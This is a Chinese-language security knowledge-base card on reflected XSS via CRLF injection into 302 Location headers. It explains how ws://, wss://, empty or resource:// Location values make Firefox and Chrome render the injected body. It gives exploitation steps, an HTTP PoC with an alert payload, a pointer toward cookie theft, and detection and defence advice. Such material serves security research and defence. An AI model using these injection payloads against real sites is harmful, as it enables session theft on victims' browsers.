---
id: web-generic-crlf-location-302-body-xss-ws-scheme
title: Location 302 响应体反射 XSS：CRLF 注入正文后，用 ws/wss/空 Location 让浏览器渲染 302 页面
type: scenario
domain: web
path: web/generic/crlf
technique: location-302-crlf-body-xss-scheme-bypass
tags:
- web
- crlf
- xss
- location
- response-splitting
- 302
- firefox
- chrome
- scheme-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V974
  verified_at: '2026-11-20T21:12:08+08:00'
  notes: 已对照原文核对：Location 原样回显且解析 CR/LF，%0A%0A 结束响应头注入 HTML/JS 正文；普通 302 不渲染正文，IANA scheme fuzz 发现 ws://、wss:// 仅在 Firefox 82.0.2 触发同源 XSS；延伸的空 Location 在 Chrome 86.0.4240.111、resource:// 在 Firefox 81 可执行，均与原文及图片01-05一致。路径 web/generic/crlf 合法；卡内无来源标注、原文链接、署名或文章 ID 等元数据（示例域名仅用于技术演示）。dedup 仅与自身 draft 重复，top 相关候选为 Location 响应拆分/Set-Cookie 卡，非同链。原文仅给浏览器实测版本，非受影响版本区间，未设 affected_versions；confidence medium 合理。未验证点：未在浏览器复现。
url: /docs/web/generic/crlf/web-generic-crlf-location-302-body-xss-ws-scheme/
draft: false
kb_aliases:
- 302 响应体 XSS
- Location CRLF XSS
- ws:// 绕过 302
- 空 Location XSS
- resource:// XSS
- 302 body XSS
---

## 一句话结论

当应用把 URL 参数原样拼进 302 响应的 `Location` 头且不过滤换行时，可用 `%0A%0A` 结束响应头并把 `<script>` 注入响应体；常规浏览器不渲染 302 正文，但把 `Location` 值改成以 `ws://`/`wss://` 开头（火狐实测）或留空 `Location`（Chrome 实测）、使用 `resource://`（火狐实测）时，浏览器会渲染响应体，从而在目标域执行反射 XSS。

## 原理

- **注入点**：服务端用类似 `Location: <参数>` 的方式拼接跳转目标，且对 `%0A`/`%0D` 不做过滤。HTTP 头以 CRLF 分隔，注入两个换行即表示头部结束、后续字节成为响应体，因此 `<script>alert(document.domain)</script>` 可被写入 302 响应正文。
- **为何普通 302 不执行**：302 是重定向响应，浏览器收到后直接导航到 `Location` 指向的地址，不渲染响应体，注入的脚本不会执行。
- **绕过思路**：让 `Location` 指向"无法作为页面导航"的特殊 URI scheme，浏览器放弃跳转而回退渲染响应体，且响应体来自原目标域，脚本以目标域身份执行。基于 IANA URI scheme 列表做 fuzz，原文发现 `ws://` 与 `wss://` 可在火狐（82.0.2 实测）触发；后续公开讨论补充：空 `Location` 头在 Chrome（86.0.4240.111 实测）可执行，`resource://` 在火狐 81 可执行。
- **为什么成立**：302 响应体与响应头同源于目标服务器；只要浏览器因 scheme 无法导航而渲染 body，同源策略归属仍是受害站点域，脚本可读取该域 Cookie/DOM（受 HttpOnly 等限制）。
- **版本相关性**：协议白名单与 302 正文渲染行为由浏览器实现决定，随版本变化；需按目标浏览器实测，不能假定所有浏览器通用。

## 触发条件

- 存在一个把用户可控参数写入 302 响应 `Location` 头且未过滤 CR/LF 的跳转功能（原文目标为 Python BaseHTTP 实现）。
- 参数解码后允许换行；若仅允许 `%0A` 不允许 `%0D`，用 `\n\n` 结束头部即可。
- 受害者使用可被特定 scheme 绕过的浏览器版本（火狐对 ws/wss/resource，Chrome 对空 Location）。
- 攻击者可诱导受害者访问构造好的链接（反射型）。

## 利用步骤

1. 确认回显：请求 `?redir=https://example.com`，响应 `Location: https://example.com`，说明参数原样进入跳转头。
2. 确认 CRLF：请求 `?redir=https://example.com%0AInjected-Header:%20value`，响应中出现独立的 `Injected-Header: value`，说明未过滤换行。
3. 注入正文：`?redir=https://example.com%0A%0A<script>alert(1)</script>`，确认 302 响应体中出现脚本，但浏览器不渲染、不执行。
4. 换 scheme 绕过：把 Location 值改为 `ws://example.com%0A%0A<script>alert(document.domain)</script>`（或 `wss://`），在火狐打开，确认弹窗显示目标域且未发生跳转。
5. 变体：空 `Location` 头 + 正文脚本（Chrome）；`resource://` 前缀（火狐 81+）。逐一按目标浏览器版本实测。
6. 成功后可进一步在响应体中注入窃取 Cookie/DOM 的脚本，完成反射型 XSS 的实际危害。

## PoC

请求（ws:// 绕过，火狐）：

```http
GET /?redir=ws://example.com%0A%0A%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
Host: target
```

响应形态：

```http
HTTP/1.1 302 Found
Content-Type: text/html
Location: ws://example.com

<script>alert(document.domain)</script>
```

浏览器打开该 URL 后不跳转，弹出目标域名字符串。

## 变体与关联

- scheme 变体：`ws://`、`wss://`（火狐）；空 `Location`（Chrome）；`resource://`（火狐）。公开威胁研究还提到 `mailto://` 先例（未在当前环境复现）。
- 注入变体：单个换行注入响应头（Set-Cookie 覆盖等），双换行注入正文；与既有 Location CRLF 注入卡同源，区别在本卡目标是响应体 XSS。
- 关联：[[web-generic-crlf-php-header-location-response-splitting]]（Location CRLF 注入 Set-Cookie）、[[web-generic-crlf-nginx-uri-location-set-cookie]]（网关侧 Location 注入）、[[web-generic-crlf-tiny-http-header-value-csp-bypass-csrf-xss]]（响应头注入导致 XSS）。
- 边界：浏览器版本修复该渲染差异后失效；服务器过滤 CR/LF 或对跳转目标做协议白名单（仅 http/https）后失效。

## 检测与防御

- 检测：URL 参数中出现 `%0a`/`%0d`/`%0a%0a`；302 响应体含 HTML/脚本；`Location` 头出现非 http/https scheme 或为空；同一跳转参数返回异常响应体。
- 防御：跳转目标做严格白名单（仅 http/https 且校验主机），拒绝 CR/LF 与反斜杠；使用框架的固定重定向 API，不要拼接原始参数；响应头输出编码；WAF 拦截 Location 参数中的换行编码；对重要站点强制 CSP 降低 XSS 收益。
